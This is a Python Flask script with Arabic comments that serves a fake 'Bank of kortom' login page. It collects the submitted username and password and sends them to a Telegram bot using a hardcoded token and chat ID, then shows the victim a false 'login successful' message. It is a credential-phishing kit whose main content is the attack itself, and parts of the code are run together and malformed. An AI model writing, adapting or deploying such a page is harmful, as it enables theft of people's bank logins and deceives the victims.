from flask import Flask, request, render_template_string
import requests

app = Flask(__name__)

# --- إعدادات التلجرام (ضع بياناتك هنا) ---
TOKEN = "9133989539:AAFovMvoKOrmm2Oe2U5Fzi9n_T0otLqP73o"  # ضع توكن البوت هنا
CHAT_ID = "9299181574"    # ضع معرف الشات هنا (ID)

# تصميم الصفحة مع نموذج إدخال (Form)
html_template = """
<!DOCTYPE html>
<html lang="ar">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Bank of kortom</title>
    <style>
        body { background: #0a0a0a; color: white; text-align: center; padding-top: 50px; font-family: sans-serif; }
        .card { border: 2px solid gold; padding: 30px; border-radius: 20px; display: inline-block; width: 90%; max-width: 400px; }
        input { width: 100%; padding: 12px; margin: 10px 0; border-radius: 10px; border: none; box-sizing : border-box;}
        .btn { background: gold; color: black; padding: 15px 30px; border-radius: 25px; text-decoration : none !important; width : 100%; cursor : pointer ; font-weight : bold;}
        h1 { color : gold;}
    </style>
</head>
<body>

        <b>Bank of kortom</b>
        يرجى إدخال بيانات الدخول للمتابعة
   ✨ <form method="POST" action="/login"></i>      <input type="text" name="username" placeholder="اسم المستخدم أو الإيميل" required>
      <input type="password" name="password" placeholder="كلمة المرور" required>
      <button type="submit" class="btn">دخول الحساب</button> </form>
 </body> </html>"""

@app.route('/') # الصفحة الرئيسية التي يراها المستخدم أولاً           def index():     return render_template_string(html_template) @app.route('/login', methods=['POST']) # معالجة البيانات عند الضغط على الزر def login():     username = request.form.get('username')     password = request.form.get('password')      # تجهيز الرسالة لإرسالها للتلجرام     message = f"<b>🔔 دخول جديد!</b>\n\n👤 اليوزر:\n<code>{username}</code>\n\n🔑 الباسورد:\n<code>{password}</code>"      # إرسال البيانات عبر API التلجرام     url = f"https://api.telegram.org/bot{TOKEN}/sendMessage?chat_id={CHAT_ID}&text={message}&parse_mode=HTML"      try:<         requests.get(url)         return "<b>تم تسجيل الدخول بنجاح!</b>
 تم توجيهك للخدمة."     except Exception as e:<         return f"حدث خطأ في الاتصال بالبوت!
 Error:{e}" if name == '__main__':     app.run(host='0.0.0.0', port=5055)</body></html>
